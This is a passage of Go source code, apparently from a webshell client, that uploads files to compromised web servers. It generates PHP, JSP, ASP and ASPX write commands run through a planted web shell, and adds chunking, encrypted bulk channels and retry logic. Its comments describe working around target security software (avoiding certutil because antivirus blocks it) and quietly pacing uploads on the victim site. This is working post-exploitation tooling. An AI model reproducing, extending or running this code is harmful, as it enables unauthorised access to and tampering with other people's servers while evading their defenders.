func (s *Service) ReadText(ctx context.Context, card *model.Card, path string) (string, int64, string, error) {
	data, err := s.ReadAll(ctx, card, path)
	if err != nil {
		return "", 0, "", err
	}
	enc := shell.DetectEncoding(data)
	text := httpx.DecodeBytes(data, enc, "")
	slog.Debug("fileops: 读取文本成功", "card", card.Name, "type", card.Type, "path", path,
		"bytes", len(data), "encoding", enc)
	return text, int64(len(data)), enc, nil
}

// jspB64Expr 把 base64 变成 Java 字符串表达式。
// JVM 单个字符串常量上限 64KB；大块 base64 拆成多个字面量后用 String.join
// 在目标机运行时拼接，避免 javac 的 "constant string too long"。
func jspB64Expr(b64 string) string {
	const maxPart = 60000
	if len(b64) <= maxPart {
		return `"` + b64 + `"`
	}
	parts := make([]string, 0, len(b64)/maxPart+1)
	for len(b64) > 0 {
		n := maxPart
		if len(b64) < n {
			n = len(b64)
		}
		parts = append(parts, `"`+b64[:n]+`"`)
		b64 = b64[n:]
	}
	return `String.join("", ` + strings.Join(parts, ", ") + `)`
}

// ---- 写 ----

// WriteAll 覆盖/新建写文件（base64 直写）。
func (s *Service) WriteAll(ctx context.Context, card *model.Card, path string, data []byte, overwrite bool) OpResult {
	defer s.invalidateListCache(card)
	if s.preferShell(card, normPath(path)) {
		if res := s.phpShellWriteAll(ctx, card, path, data, overwrite, nil); res.Success {
			return res
		}
	}
	res := s.writeSingle(ctx, card, path, data, overwrite, TimeoutUpload)
	if !res.Success && s.shellReady(card) {
		res = s.phpShellWriteAll(ctx, card, path, data, overwrite, nil)
	}
	if !res.Success {
		return res
	}
	// writeSingle 回执已带最终大小时不再多发一个校验包。
	if !verifiedByDetail(res, int64(len(data))) {
		if err := s.verifyUploadSize(ctx, card, path, int64(len(data))); err != nil {
			// 编辑器保存是覆盖写：校验失败时保留目标文件（可能已被截断），由用户决定重试/恢复，
			// 不能像新上传那样直接删掉。
			return failResult(err.Error(), "SIZE_MISMATCH")
		}
	}
	return okResult("文件保存成功")
}

var reOpSize = regexp.MustCompile(`(?i)OK[:\s]+(\d+)`)

// parseOpSize 解析写块返回的 "OK:<文件字节数>"（PHP/JSP/ASP）或
// "OK<tab><文件字节数>"（CS WriteBase64/AppendBase64/MergeParts）。
func parseOpSize(detail string) (int64, bool) {
	m := reOpSize.FindStringSubmatch(detail)
	if len(m) != 2 {
		return 0, false
	}
	v, err := strconv.ParseInt(m[1], 10, 64)
	if err != nil {
		return 0, false
	}
	return v, true
}

// verifiedByDetail 判断写操作回执是否已自带与期望一致的文件大小。
// PHP/JSP 源码写、ASP certutil 解码、C# WriteBase64 都回 OK:<size>；
// 预编译 op 类（AsWrite t/n 模式、DotnetExec 写）的 truncate 模式只回 OK，
// parseOpSize 解析不到时返回 false，调用方照常补一次大小校验包。
func verifiedByDetail(res OpResult, want int64) bool {
	got, ok := parseOpSize(res.Detail)
	return ok && got == want
}

// verifyUploadSize 向目标复核最终文件大小：回执未带大小时的最终判据。
func (s *Service) verifyUploadSize(ctx context.Context, card *model.Card, path string, want int64) error {
	got, err := s.FileSize(ctx, card, path)
	if err != nil {
		return fmt.Errorf("上传后校验大小失败: %w", err)
	}
	if got != want {
		return fmt.Errorf("上传后大小不一致：本地 %d 字节，目标 %d 字节", want, got)
	}
	return nil
}

// Upload 上传文件（按语言自动分块；progress 可空，回调已传输字节数）。
// 失败或取消时尽力回滚（删除半截文件）。
func (s *Service) Upload(ctx context.Context, card *model.Card, path string, data []byte, overwrite bool, progress ProgressFunc) OpResult {
	defer s.invalidateListCache(card)
	if s.preferShell(card, normPath(path)) {
		if res := s.phpShellWriteAll(ctx, card, path, data, overwrite, progress); res.Success {
			return res
		}
	}
	res := s.uploadCore(ctx, card, path, data, overwrite, progress)
	if !res.Success && s.shellReady(card) {
		if sres := s.phpShellWriteAll(ctx, card, path, data, overwrite, progress); sres.Success {
			return sres
		}
	}
	// 兜底：目标 JVM 的文件系统编码是 ASCII（LC_ALL=C 的 Linux Tomcat）时，
	// 中文路径在 Paths.get 里直接抛 unmappable。改走 ASCII 临时名 + shell 改名：
	// 整条命令是纯 ASCII（printf %b 八进制转义拼文件名），不依赖 JVM 编码。
	if !res.Success && langOf(card) == "JSP" && !isASCIIPath(normPath(path)) &&
		isJSPNameEncodingFailure(res.Message+res.Detail) {
		slog.Info("fileops: 目标 JVM 无法编码文件名，改用 ASCII 临时名 + shell 改名",
			"card", card.Name, "path", path)
		return s.uploadJSPAsciiTemp(ctx, card, path, data, overwrite, progress)
	}
	return res
}

// uploadCore 是正常上传路径（单请求 / 分块 / 各语言专用通道）。
func (s *Service) uploadCore(ctx context.Context, card *model.Card, path string, data []byte, overwrite bool, progress ProgressFunc) OpResult {
	lang := langOf(card)
	total := int64(len(data))

	switch lang {
	case "ASP":
		return s.uploadChunked(ctx, card, path, data, overwrite, tunnelChunk(card, chunkASP), progress)
	case "PHP":
		// 原生 bulk 优先（原始密文分块，无双重 base64 膨胀）；失败回退下面的常规路径。
		if s.bulkNativeCap(ctx, card) {
			if res := s.uploadBulkNative(ctx, card, path, data, overwrite, progress); res.Success {
				return res
			}
		}
		chunk := tunnelChunk(card, chunkPHP)
		if total > int64(chunk) {
			return s.uploadChunked(ctx, card, path, data, overwrite, chunk, progress)
		}
	case "JSP":
		if s.bulkNativeCap(ctx, card) {
			if res := s.uploadBulkNative(ctx, card, path, data, overwrite, progress); res.Success {
				return res
			}
		}
		maxChunk := jspUploadMaxChunk(card)
		if total > int64(initialUploadChunk(maxChunk)) {
			return s.uploadChunked(ctx, card, path, data, overwrite, maxChunk, progress)
		}
	case "ASPX", "ASHX", "ASMX":
		// U2 原生分块通道（首选）：注册随机 AES/HMAC 密钥后，分块以原始
		// AES-CBC+HMAC-SHA256 密文直接 POST，壳端走 .NET 原生实现——不经
		// C# 编译、不做 base64、也不用自实现的 GCM，壳端 CPU 成本极低，
		// 大文件上传时普通命令不再被拖慢。
		if s.rawBulkCap != nil && s.rawBulkPost != nil && s.rawWrite != nil && s.rawBulkCap(ctx, card) {
			return s.uploadBulkCS(ctx, card, path, data, overwrite, progress)
		}
		// U1 原生上传帧：文件字节直接进加密帧，壳端不编译 C# 源码。
		if s.rawCap != nil && s.rawWrite != nil && s.rawCap(ctx, card) {
			return s.uploadRawCS(ctx, card, path, data, overwrite, progress)
		}
		chunk := tunnelChunk(card, chunkASPX)
		if total > int64(chunk) {
			return s.uploadChunked(ctx, card, path, data, overwrite, chunk, progress)
		}
	}

	// 单请求路径：没有中间进度可报，先立一个 0/Total 的帧，UI 才能显示「传输中」而不是空白。
	if progress != nil {
		progress(Progress{Total: total})
	}
	res := s.writeSingle(ctx, card, path, data, overwrite, TimeoutUpload)
	if res.Success {
		if progress != nil {
			progress(Progress{Done: total, Total: total, Stage: StageVerify})
		}
		// 回执已带最终大小（PHP/JSP/ASP/CS 源码写）时跳过校验包；
		// 只有预编译 op 类的纯 OK 回执才补一次 FileSize 复核。
		if !verifiedByDetail(res, total) {
			if err := s.verifyUploadSize(ctx, card, path, total); err != nil {
				s.deleteQuiet(ctx, card, path, false)
				return failResult(err.Error(), "SIZE_MISMATCH")
			}
		}
	}
	return res
}

// writeSingle 单块写。
func (s *Service) writeSingle(ctx context.Context, card *model.Card, path string, data []byte, overwrite bool, timeout time.Duration) OpResult {
	lang := langOf(card)
	p := sanitizePath(normPath(path), lang)
	b64 := base64.StdEncoding.EncodeToString(data)

	var cmd string
	switch lang {
	case "PHP":
		// 成功回执带文件大小（OK:<size>）：调用方据此跳过额外的大小校验包。
		if overwrite {
			cmd = "file_put_contents('" + p + "', base64_decode('" + b64 + "'));" +
				"echo file_exists('" + p + "') ? 'OK:'.filesize('" + p + "') : 'FAIL';"
		} else {
			cmd = "if (file_exists('" + p + "')) { echo 'EXISTS'; } else { " +
				"file_put_contents('" + p + "', base64_decode('" + b64 + "'));" +
				"echo file_exists('" + p + "') ? 'OK:'.filesize('" + p + "') : 'FAIL'; }"
		}
	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			if overwrite {
				cmd = jpsexec.Call(jpsexec.OpWrite, p, b64, "t")
			} else {
				cmd = jpsexec.Call(jpsexec.OpWrite, p, b64, "n")
			}
			break
		}
		if overwrite {
			cmd = "java.nio.file.Files.write(java.nio.file.Paths.get(\"" + p + "\"), java.util.Base64.getDecoder().decode(" + jspB64Expr(b64) + "));" +
				"out.print(\"OK:\" + java.nio.file.Files.size(java.nio.file.Paths.get(\"" + p + "\")));"
		} else {
			cmd = "if (java.nio.file.Files.exists(java.nio.file.Paths.get(\"" + p + "\"))) { out.print(\"EXISTS\"); } else { " +
				"java.nio.file.Files.write(java.nio.file.Paths.get(\"" + p + "\"), java.util.Base64.getDecoder().decode(" + jspB64Expr(b64) + "));" +
				"out.print(\"OK:\" + java.nio.file.Files.size(java.nio.file.Paths.get(\"" + p + "\"))); }"
		}
	case "ASP":
		// 纯 VBScript（MSXML + ADODB.Stream）解码写盘，不启动 cmd/certutil：
		// 目标机安全软件常拦截/挂起 certutil，改为进程内写盘后单请求即完成。
		cmd = aspWriteFileChunkScript(vbsString(p), b64, false, !overwrite)
	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			if overwrite {
				cmd = jpsexec.CallDotNet(jpsexec.OpWrite, p, b64, "t")
			} else {
				cmd = jpsexec.CallDotNet(jpsexec.OpWrite, p, b64, "n")
			}
			break
		}
		if overwrite {
			cmd = csgen.WriteBase64(csDialectOf(card), normPath(path), b64)
		} else {
			cmd = csWriteNoOverwrite(csDialectOf(card), normPath(path), b64)
		}
	default:
		return failResult("保存文件失败", "不支持的Shell类型: "+lang)
	}

	op, detail, err := s.execOp(ctx, card, cmd, timeout)
	if err != nil {
		return failResult("文件保存失败: "+explainUploadFailure(p, err.Error()), err.Error())
	}
	switch {
	case op.OK():
		// 把目标回执留在 Detail 里：带大小时调用方跳过额外的校验包。
		r := okResult("文件保存成功")
		r.Detail = detail
		return r
	case op.Exists():
		return failResult("文件已存在，如需覆盖请选择覆盖模式", detail)
	default:
		return failResult("文件保存失败: "+explainUploadFailure(p, opDetail(op.Detail, detail)), detail)
	}
}

// uploadChunked 分块上传（overwrite=false 时先检查存在；第一块截断写，后续块追加）。
func (s *Service) uploadChunked(ctx context.Context, card *model.Card, path string, data []byte, overwrite bool, chunk int, progress ProgressFunc) OpResult {
	return s.uploadChunkedStat(ctx, card, path, data, overwrite, chunk, progress, nil)
}

// isTransientFileLock 识别“文件被其它进程临时占用”（Windows 杀软扫描、索引器、
// 上一个写入句柄未释放等）。这类失败通常发生在打开文件时，退避几秒即可恢复。
func isTransientFileLock(msg string) bool {
	m := strings.ToLower(msg)
	for _, needle := range []string{
		"另一个程序正在使用此文件",
		"进程无法访问",
		"文件正由另一进程使用",
		"being used by another process",
		"used by another process",
		"cannot access the file",
		"sharing violation",
	} {
		if strings.Contains(m, strings.ToLower(needle)) {
			return true
		}
	}
	return false
}

// explainUploadFailure 把各语言底层写文件失败统一翻译成可执行的提示。
// ASP 的 findstr、PHP 的 file_put_contents、JSP 的 Files.write 在目标目录/文件
// 不可写时给出的原始错误差异很大（“findstr: Access is denied.” 之类），
// 直接抛给用户很难判断是网络问题还是权限问题。
// isPayloadTooLarge 识别目标拒绝请求体：IIS 经典 ASP 超限时 Request.Form
// 解析失败，壳会返回 400 "R400:body=0"；IIS 也可能直接 413 或 ASP 0104。
func isPayloadTooLarge(msg string) bool {
	m := strings.ToLower(msg)
	for _, needle := range []string{
		"413", "request entity too large", "request too large",
		"r400:body=0", "asp 0104", "0104", "exceeds the limit",
		"请求体过大", "请求实体过大",
	} {
		if strings.Contains(m, strings.ToLower(needle)) {
			return true
		}
	}
	return false
}

// isWindowsTargetPath 判断目标路径是 Windows 风格（用于选择授权提示）。
func isWindowsTargetPath(p string) bool {
	if len(p) >= 2 && p[1] == ':' {
		return true
	}
	return strings.Contains(p, `\`)
}

func explainUploadFailure(target, msg string) string {
	lower := strings.ToLower(msg)
	if isTransientFileLock(msg) {
		return "目标端有程序正在占用上传文件（多见于杀毒软件实时扫描刚写入的 exe）：已自动退避重试仍失败。" +
			"请把目标目录加入杀软白名单后重新开始，或稍等几秒重试。原始信息: " + msg
	}
	for _, needle := range []string{
		"access is denied", "access denied", "permission denied",
		// .NET 的 UnauthorizedAccessException 措辞（"Access to the path '...' is denied."），
		// 与 cmd/findstr 的 "Access is denied" 不同，漏掉时用户只会看到原始异常。
		"access to the path", "unauthorizedaccessexception",
		"拒绝访问", "访问被拒绝", "权限不足", "无写入权限",
	} {
		if strings.Contains(lower, needle) {
			dirHint := "C:/Windows/Temp"
			grantHint := `icacls "<目标目录>" /grant "IIS APPPOOL\<应用池名>:(OI)(CI)M"`
			if !isWindowsTargetPath(target) {
				dirHint = "/tmp"
				grantHint = "chmod 775 <目标目录>"
			}
			return fmt.Sprintf(
				"目标不可写：%s（%s）。当前 WebShell 用户没有该目录的写权限，请改用可写目录（例如 %s）；或以管理员身份授权后重试：%s。"+
					"若同目录新文件能传、只有这一个文件失败，通常是目标已存在同名文件且属主/属性不同（例如之前由管理员或其他用户创建）：先删除或改名再传（rd/del、attrib -r）。",
				target, msg, dirHint, grantHint,
			)
		}
	}
	switch {
	case strings.Contains(lower, "context canceled") || strings.Contains(msg, "已取消"):
		return "上传已取消"
	case isPayloadTooLarge(msg):
		return fmt.Sprintf(
			"目标拒绝了请求体（HTTP 400/413）：%s。请调大 IIS AspMaxRequestEntityAllowed / maxAllowedContentLength，或降低分块（环境变量 ASPARTAME_ASP_CHUNK，单位字节）。原始信息: %s",
			target, msg,
		)
	case strings.Contains(lower, "forcibly closed") || strings.Contains(lower, "connection reset") ||
		strings.Contains(lower, "broken pipe") || strings.Contains(lower, "wsasend") || strings.Contains(lower, "wsarecv"):
		return "连接被目标重置（IIS 线程池被长命令占满 / 应用池回收时常见，分块已带自动重试）：稍后重试，或避免上传同时执行大量长命令。原始信息: " + msg
	case strings.Contains(lower, "bad gateway") || strings.Contains(lower, "http 502") || strings.Contains(lower, "status 502"):
		return "代理/网关返回 502（后端不可达或被拦截）：检查卡片代理地址、端口与认证，以及目标 IIS 是否存活。原始信息: " + msg
	case strings.Contains(lower, "gateway timeout") || strings.Contains(lower, "http 504") || strings.Contains(lower, "status 504"):
		return "代理/网关返回 504（后端处理超时）：目标可能卡在 findstr/certutil；稍后重试或降低分块大小。原始信息: " + msg
	case strings.Contains(lower, "请求超时") || strings.Contains(lower, "timeout"):
		return "请求超时：目标处理分块过慢或链路中断。可降低分块大小、检查代理稳定性后重试。原始信息: " + msg
	case strings.Contains(lower, "asp 0104") || strings.Contains(lower, "0104"):
		return "目标经典 ASP 请求体上限过小（IIS AspMaxRequestEntityAllowed，默认约 200KB）：已自动降低分块仍失败时，" +
			"请调大该值或改用 Base64/其他壳。原始信息: " + msg
	case strings.Contains(lower, "连接失败"):
		return "连接目标失败（" + msg + "）：检查 URL、目标 IIS 是否存活、代理地址/端口/认证；HTTPS 自签证书已自动放行。"
	}
	return msg
}

// uploadChunkedStat 在分块上传时可选记录每块耗时（stats 非 nil 时；speed 子命令用）。
//
// 分块大小是自适应的：首块固定 256KB 先探路，再按单块耗时放大/缩小。
// 固定 2MB 块在慢目标上单块要十几秒，期间进度条/速率会长时间不动，
// 看起来像卡死；自适应后慢目标也能每几秒上报一次进度。
func (s *Service) uploadChunkedStat(ctx context.Context, card *model.Card, path string, data []byte, overwrite bool, chunk int, progress ProgressFunc, stats *[]ChunkTiming) OpResult {
	maxChunk := tunnelChunk(card, chunk)
	partChunk := initialUploadChunk(maxChunk)
	lang := langOf(card)
	if lang == "ASP" {
		// .b64 是各块 base64 文本直接拼接后一次性 certutil -decode：
		// 每块必须是 3 字节倍数，否则块尾的 '=' 填充会让后续块解码失败。
		// 首块固定 60KB（已知稳定），成功后按 chunkASP 放大；遇到 400/413
		// （IIS AspMaxRequestEntityAllowed 太小）会在下面自动降块重试。
		// ASCII 壳的 body = ASCII(base64(块)) ≈ 4 倍原文，必须压到 40KB 以内
		// 才能低于 IIS 经典 ASP 默认 200KB 的请求体上限。
		capChunk := chunkASP
		if strings.EqualFold(strings.TrimSpace(card.Encryptor), "ASCII") && capChunk > chunkASPASCII {
			capChunk = chunkASPASCII
		}
		if maxChunk > capChunk {
			maxChunk = capChunk
		}
		maxChunk = alignChunk3(maxChunk)
		if maxChunk < minASPChunk {
			maxChunk = alignChunk3(minASPChunk)
		}
		if partChunk > 60_000 {
			partChunk = 60_000
		}
		if partChunk > capChunk {
			partChunk = capChunk
		}
		partChunk = alignChunk3(partChunk)
		if partChunk > maxChunk {
			partChunk = maxChunk
		}
	}
	p := sanitizePath(normPath(path), lang)

	if !overwrite {
		if exists, _ := s.Exists(ctx, card, path); exists {
			return failResult("文件已存在，如需覆盖请选择覆盖模式", "EXISTS")
		}
	}

	total := len(data)
	// 新 ASP 壳支持原生 bulk：U0 注册 + AES-256-CBC/HMAC POST，
	// 解密/落盘在壳内用 .NET + ADODB 完成，绕开 JScript AES-GCM/VBScript/findstr。
	if lang == "ASP" && stats == nil && s.bulkCap != nil && s.bulkPost != nil &&
		total >= 1<<20 && isASCIIPath(p) && s.bulkCap(ctx, card) {
		return s.uploadBulkASP(ctx, card, path, data, progress)
	}
	// 新 ASP 壳支持多会话：只有显式放开多路时才按区间并行（默认单路），
	// 单个请求仍是 60KB；旧壳没有 SESSIONS=multi，自动走下面的串行路径。
	if lang == "ASP" && stats == nil && uploadWorkers() > 1 && s.multiSess != nil &&
		total >= 4*maxChunk && s.multiSess(ctx, card) {
		return s.uploadChunkedParallelASP(ctx, card, path, data, maxChunk, progress)
	}
	var done int64
	chunkNo := 0
	// “文件被占用”重试计数：同一个块最多退避重试 3 次（1s/2s/3s）。
	lockRetries := 0
	// 每块回执都带 OK:<当前大小> 且逐块比对通过时，最后一块的回执已经证明
	// 最终大小正确，循环结束不再多发一个 FileSize 校验包。
	lastChunkSizeVerified := false
	// 块间让路：把目标工作线程/磁盘让给站点自己的业务请求。
	// speed 基准（stats != nil）不做让路，否则测不出真实吞吐。
	tuner, paced := newPaceTuner()
	if stats != nil {
		paced = false
	}
	slog.Debug("fileops: 分块上传保护", "card", card.Name, "lang", lang,
		"chunkBytes", partChunk, "paced", paced, "paceMs", uploadPace().Milliseconds())
	// 半途而废必须清掉残骸：既释放目标磁盘，也让下次上传从 0 开始而不是接在半截文件后。
	rollback := func() {
		// 取消后原 ctx 已失效：清理用独立 ctx，否则半截文件/部件会留在目标上。
		rctx, cancel := context.WithTimeout(context.WithoutCancel(ctx), 30*time.Second)
		defer cancel()
		s.deleteQuiet(rctx, card, path, false)
	}
	for i := 0; i < total; {
		// 每块之间检查取消：execOp 只保证当前请求中断，循环本身要自己刹车。
		if cerr := ctx.Err(); cerr != nil {
			rollback()
			return failResult(fmt.Sprintf("上传已取消: %v", cerr), DetailCanceled)
		}
		end := i + partChunk
		if end > total {
			end = total
		}
		piece := data[i:end]
		b64 := base64.StdEncoding.EncodeToString(piece)
		first := i == 0
		if lockRetries == 0 {
			chunkNo++
		}

		var cmd string
		switch lang {
		case "PHP":
			if first {
				cmd = "file_put_contents('" + p + "', base64_decode('" + b64 + "'));" +
					"echo file_exists('" + p + "') ? 'OK:'.filesize('" + p + "') : 'FAIL';"
			} else {
				cmd = "file_put_contents('" + p + "', base64_decode('" + b64 + "'), FILE_APPEND);" +
					"echo 'OK:'.filesize('" + p + "');"
			}
		case "JSP":
			if jpsexec.IsMode(card.Encryptor) {
				if first {
					cmd = jpsexec.Call(jpsexec.OpWrite, p, b64, "t")
				} else {
					cmd = jpsexec.Call(jpsexec.OpWrite, p, b64, "a")
				}
				break
			}
			if first {
				cmd = "java.nio.file.Files.write(java.nio.file.Paths.get(\"" + p + "\"), java.util.Base64.getDecoder().decode(" + jspB64Expr(b64) + "), " +
					"java.nio.file.StandardOpenOption.CREATE, java.nio.file.StandardOpenOption.TRUNCATE_EXISTING, java.nio.file.StandardOpenOption.WRITE);" +
					"out.print(\"OK:\" + java.nio.file.Files.size(java.nio.file.Paths.get(\"" + p + "\")));"
			} else {
				cmd = "java.nio.file.Files.write(java.nio.file.Paths.get(\"" + p + "\"), java.util.Base64.getDecoder().decode(" + jspB64Expr(b64) + "), " +
					"java.nio.file.StandardOpenOption.CREATE, java.nio.file.StandardOpenOption.APPEND, java.nio.file.StandardOpenOption.WRITE);" +
					"out.print(\"OK:\" + java.nio.file.Files.size(java.nio.file.Paths.get(\"" + p + "\")));"
			}
		case "ASP":
			// 每块直接由 ASP 进程内的 MSXML 解码 + ADODB.Stream 写/追加到目标文件，
			// 不再经 cmd/findstr 写 .b64 再 certutil 合并（后者在 360 环境会挂起）。
			cmd = aspWriteFileChunkScript(vbsString(p), b64, !first, false)
		case "ASPX", "ASHX", "ASMX":
			if jpsexec.IsDotNetMode(card.Encryptor) {
				if first {
					cmd = jpsexec.CallDotNet(jpsexec.OpWrite, p, b64, "t")
				} else {
					cmd = jpsexec.CallDotNet(jpsexec.OpWrite, p, b64, "a")
				}
				break
			}
			d := csDialectOf(card)
			if first {
				cmd = csgen.WriteBase64(d, p, b64)
			} else {
				cmd = csgen.AppendBase64(d, p, b64)
			}
		default:
			return failResult("上传失败", "该目标不支持分块上传")
		}

		t0 := time.Now()
		op, detail, err := s.execOp(ctx, card, cmd, TimeoutUpload)
		if stats != nil {
			st := ChunkTiming{Index: len(*stats), Bytes: len(piece), Elapsed: time.Since(t0)}
			if err != nil {
				st.Err = err.Error()
			} else if !op.OK() {
				st.Err = opDetail(op.Detail, detail)
			}
			*stats = append(*stats, st)
		}
		if err != nil || !op.OK() {
			msg := opDetail(op.Detail, detail)
			if err != nil {
				// 把响应体一起并进来：HS 500 时真正的线索（如 ASP 0104 / 413）在 body 里。
				msg = err.Error() + " " + msg
			}
			if isPayloadTooLarge(msg) && partChunk > minASPChunk {
				next := alignChunk3(partChunk / 2)
				if next < minASPChunk {
					next = alignChunk3(minASPChunk)
				}
				slog.Warn("fileops: 目标拒绝大请求体，降低分块后重试", "card", card.Name,
					"path", p, "from", partChunk, "to", next, "err", clip(msg, 200))
				partChunk = next
				maxChunk = next // 本次上传不再尝试更大的块
				continue
			}
			if isTransientFileLock(msg) && lockRetries < 3 {
				// 目标端杀软/索引器会临时占用刚写入的文件。先确认这一块尚未写入字节，
				// 再退避重试——直接重试 APPEND 可能把同一块重复追加。
				sz, sizeErr := s.FileSize(ctx, card, path)
				safe := (sizeErr == nil && sz == done) || (sizeErr != nil && done == 0)
				if safe {
					lockRetries++
					delay := time.Duration(lockRetries) * time.Second
					slog.Warn("fileops: 目标文件被临时占用，退避后重试当前块", "card", card.Name,
						"path", p, "chunk", chunkNo, "retry", lockRetries, "delay", delay, "err", clip(msg, 200))
					if !sleepCtx(ctx, delay) {
						rollback()
						return failResult(fmt.Sprintf("上传已取消: %v", ctx.Err()), DetailCanceled)
					}
					continue
				}
			}
			rollback()
			msg = explainUploadFailure(p, msg)
			return failResult(fmt.Sprintf("上传失败: chunk %d %s", chunkNo, msg), detail)
		}
		lockRetries = 0
		// 目标写入接口会回 OK:<文件当前大小>：逐块比对，能立刻发现截断/漏写。
		lastChunkSizeVerified = false
		if op.OK() {
			if got, ok := parseOpSize(detail); ok {
				expect := done + int64(len(piece))
				if got != expect {
					rollback()
					return failResult(fmt.Sprintf("第 %d 块大小不一致：期望 %d，目标返回 %d", chunkNo, expect, got), "SIZE_MISMATCH")
				}
				lastChunkSizeVerified = true
			}
		}
		done += int64(len(piece))
		i = end
		if progress != nil {
			progress(Progress{Done: done, Total: int64(total)})
		}
		partChunk = adaptUploadChunkFor(lang, partChunk, maxChunk, time.Since(t0))
		if lang == "ASP" {
			partChunk = alignChunk3(partChunk)
		}
		if paced && i < total {
			if !sleepCtx(ctx, tuner.next(time.Since(t0))) {
				rollback()
				return failResult(fmt.Sprintf("上传已取消: %v", ctx.Err()), DetailCanceled)
			}
		}
	}
	// 最终判据：最后一块回执已带最终大小并比对通过时直接成功（省一个校验包）；
	// 否则（ASP 部件写、旧 op 类纯 OK 回执）才补一次目标端大小复核。
	if progress != nil {
		progress(Progress{Done: done, Total: int64(total), Stage: StageVerify})
	}
	if !lastChunkSizeVerified {
		if err := s.verifyUploadSize(ctx, card, path, int64(total)); err != nil {
			rollback()
			return failResult(err.Error(), "SIZE_MISMATCH")
		}
	}
	return okResult("文件上传成功")
}

const (
	bulkASPChunk = 192 << 10

	// U1 原生上传帧（ASPX ECDH 新壳）。HTTP body ≈ 1.78 × 数据（数据→帧 base64→请求
	// base64），384KB 块约 683KB，仍低于 IIS maxRequestLength 默认 4MB 和 nginx 默认 1MB。
	// 首块仍按 256KB 探路，只有单块很快（<10s，几乎总是）才自适应升到 384KB；
	// 被目标拒绝时自动减半（不低于探路块），慢目标不会因大块更卡。
	rawChunkMax   = 384 << 10
	rawProbeChunk = 256 << 10
	// U1 单块没有 C# 源码编译开销，耗时主要是固定往返 + 目标写盘；「迟滞」阈值
	// 只用于进度/取消判断与块大小自适应。
	rawFastChunk = 10 * time.Second
	rawSlowChunk = 25 * time.Second

	bulkCSProbe = 256 << 10
)

// U2 原生分块通道：body ≈ 明文 + 52 字节（无 base64 膨胀）。1MB 块在 2 核 IIS 上
// 已验证 200~300ms/块；更大的块在长命令占用线程池时更容易排队/被 RST，故封顶 1MB。
// 首块仍按 256KB 探路，快链路自适应升到上限，慢链路停在探路块；单块写盘被磁盘/
// 杀软冻结时仍只阻塞一个块的时长，块间让路（paceTuner）继续保护站点。
// 谨慎站点可用 ASPARTAME_BULK_CHUNK（字节，256KB–2MB）压回小块。
var bulkCSChunk = resolveBulkCSChunk()

func resolveBulkCSChunk() int {
	n := 1 << 20
	if v := strings.TrimSpace(os.Getenv("ASPARTAME_BULK_CHUNK")); v != "" {
		if parsed, err := strconv.Atoi(v); err == nil && parsed >= 64<<10 {
			n = parsed
		}
	}
	if n < bulkCSProbe {
		n = bulkCSProbe
	}
	if n > 2<<20 {
		n = 2 << 20
	}
	return n
}

// errBulkResync 表示 U2 令牌状态丢失或目标长度异常，需要重注册并从部件起点重传。
var errBulkResync = errors.New("bulk upload token resync")

// parseRawOffSize 解析壳端偏移校验回执 "ERR_OFF:<当前长度>"。
func parseRawOffSize(out string) (int64, bool) {
	s := strings.TrimSpace(out)
	if !strings.HasPrefix(s, "ERR_OFF:") {
		return 0, false
	}
	v, err := strconv.ParseInt(strings.TrimSpace(strings.TrimPrefix(s, "ERR_OFF:")), 10, 64)
	if err != nil {
		return 0, false
	}
	return v, true
}

// sendBulkChunk 带偏移量发送一个 U2 分块并处理重试/断点续传：
//   - 传输错误（超时/RST/线程池排队）最多重试 3 次，同一偏移重发；
//   - "OK\t<写后长度>" 视为成功；"ERR_OFF:<写后长度>" 说明上次已写入（响应丢失），同样按成功处理；
//   - "ERR_OFF:<写前长度>" 说明未写入，重试；
//   - 令牌 404/403（应用池回收）或长度无法对齐时返回 errBulkResync，由调用方重注册后重传部件。
func (s *Service) sendBulkChunk(ctx context.Context, card *model.Card, token string, partOff int64, body []byte, n int64, random bool) (bool, error) {
	var lastErr error
	for attempt := 1; attempt <= 3; attempt++ {
		out, err := s.rawBulkPost(ctx, card, token, partOff, body, TimeoutUpload)
		if err != nil {
			if cerr := ctx.Err(); cerr != nil {
				return false, cerr
			}
			low := strings.ToLower(err.Error())
			if strings.Contains(low, "http 404") || strings.Contains(low, "http 403") {
				return false, errBulkResync
			}
			lastErr = err
			time.Sleep(time.Duration(attempt) * 400 * time.Millisecond)
			continue
		}
		if got, ok := parseRawOKSize(out); ok {
			// 随机偏移模式（U3）：回执是文件的整体长度（各 lane 并发写不同区间），
			// 无法按本块做精确比对，最终由 verifyUploadSize 统一校验。
			if random || got == partOff+n {
				return true, nil
			}
			return false, fmt.Errorf("%w：期望 %d，目标 %d", errBulkResync, partOff+n, got)
		}
		if sz, ok := parseRawOffSize(out); ok {
			switch sz {
			case partOff + n:
				return true, nil
			case partOff:
				lastErr = fmt.Errorf("目标偏移不符：已写 %d，等待 %d", sz, partOff)
				continue
			default:
				return false, fmt.Errorf("%w：目标长度 %d，本地偏移 %d", errBulkResync, sz, partOff)
			}
		}
		return false, fmt.Errorf("目标返回: %s", clip(out, 200))
	}
	if lastErr == nil {
		lastErr = fmt.Errorf("分块重试耗尽")
	}
	return false, lastErr
}

// buildRawUploadPayload 组装 U1 帧：[U][1][mode('W'|'A')] + path + 0x00 + data。
func buildRawUploadPayload(path string, mode byte, data []byte) []byte {
	buf := make([]byte, 0, 3+len(path)+1+len(data))
	buf = append(buf, 'U', '1', mode)
	buf = append(buf, path...)
	buf = append(buf, 0)
	buf = append(buf, data...)
	return buf
}

// parseRawOKSize 解析壳端 U1 回执 "OK\t<size>"（也接受 "OK:<size>"）。
func parseRawOKSize(out string) (int64, bool) {
	s := strings.TrimSpace(out)
	if !strings.HasPrefix(s, "OK") {
		return 0, false
	}
	rest := strings.TrimSpace(strings.TrimPrefix(s, "OK"))
	rest = strings.TrimPrefix(rest, ":")
	rest = strings.TrimSpace(rest)
	if rest == "" {
		return 0, false
	}
	v, err := strconv.ParseInt(rest, 10, 64)
	if err != nil {
		return 0, false
	}
	return v, true
}

func rawWriteOK(out string) bool {
	return strings.HasPrefix(strings.TrimSpace(out), "OK")
}

// rawRollback 清掉目标与（可选的）部件文件；取消后原 ctx 已失效，用独立 ctx。
func (s *Service) rawRollback(ctx context.Context, card *model.Card, path string, parts []string) {
	rctx, cancel := context.WithTimeout(context.WithoutCancel(ctx), 30*time.Second)
	defer cancel()
	s.deleteQuiet(rctx, card, path, false)
	for _, pp := range parts {
		s.deleteQuiet(rctx, card, pp, false)
	}
}

// uploadRawCS 用 U1 原生上传帧上传（壳需报告 UPLOAD=raw1）：
